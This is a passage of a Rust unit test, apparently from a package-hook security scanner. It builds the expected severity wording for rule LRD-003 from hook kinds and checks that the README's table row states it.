                Some((l, rest)) if !rest.is_empty() => format!("{} {last} {l}", rest.join(", ")),
                Some((l, _)) => (*l).to_string(),
                None => String::new(),
            }
        };
        let sev = |k: HookKind, ind: bool| k.changed_content_severity(ind).0;
        let low_new = list(names(&|k| !k.high_when_newly_added_clean()), "or");
        let high = names(&|k| sev(k, false) == Severity::High && sev(k, true) == Severity::High);
        let medium =
            names(&|k| sev(k, false) == Severity::Medium && sev(k, true) == Severity::Medium);
        let medium_ind =
            names(&|k| sev(k, false) == Severity::Low && sev(k, true) == Severity::Medium);
        let low = names(&|k| sev(k, false) == Severity::Low);
        let expected = format!(
            "New hook: Critical with payload indicators, otherwise High; on a newly added package a clean {low_new} is Low. \
Changed hook: Critical if it gains an indicator, otherwise High ({}), Medium ({}; {} with existing indicators) or Low ({} without indicators).",
            high.join(", "),
            medium.join(", "),
            medium_ind.join(", "),
            low.join(", "),
        );
        let readme =
            std::fs::read_to_string(concat!(env!("CARGO_MANIFEST_DIR"), "/../../README.md"))
                .unwrap();
        let row = readme
            .lines()
            .find(|l| l.starts_with("| LRD-003 "))
            .expect("LRD-003 row");
        assert!(
            row.contains(&expected),
            "README LRD-003 row must contain:\n{expected}\nrow:\n{row}"
        );
    }
}
